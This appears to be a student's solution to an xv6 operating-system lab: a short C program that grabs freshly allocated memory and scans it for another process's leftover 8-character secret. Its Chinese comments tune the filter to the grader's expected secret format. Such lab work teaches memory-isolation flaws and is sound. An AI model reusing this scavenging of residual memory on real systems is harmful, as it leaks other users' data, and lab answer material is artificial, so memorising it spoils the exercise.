#include "kernel/types.h"
#include "kernel/stat.h"
#include "user/user.h"

int
is_actual_secret(char *s)
{
  int len = 0;
  int has_lowercase = 0;

  // 1. 检查前 8 个字符是否全部为合法的字母或数字
  for (len = 0; len < 8; len++) {
    char c = s[len];
    if ((c >= 'a' && c <= 'z')) {
      has_lowercase = 1; // 标记包含小写字母，用来过滤纯大写十六进制垃圾
    } else if (!((c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9'))) {
      return 0; // 含有非法字符，直接排除
    }
  }

  // 2. 真实秘密后面必须紧跟字符串结束符 '\0'（即长度刚好为 8）
  if (s[len] != '\0') {
    return 0;
  }

  // 3. 官方测试的秘密具有随机性，通常必然包含小写字母
  // 如果全是数字或大写字母，很可能是系统残留的十六进制缓存（如 456789ABCDEF），排除它
  if (!has_lowercase) {
    return 0;
  }

  return 1;
}

int
main(int argc, char *argv[])
{
  // 扩大搜索范围到 64 页，确保全方位覆盖被释放的物理内存页
  int num_bytes = 64 * 4096;
  char *mem = sbrk(num_bytes);
  
  if (mem == (char*)-1) {
    exit(1);
  }

  // 逐字节扫描
  for (int i = 0; i < num_bytes - 9; i++) {
    if (is_actual_secret(&mem[i])) {
      printf("%s\n", &mem[i]);
      exit(0);
    }
  }

  exit(0);
}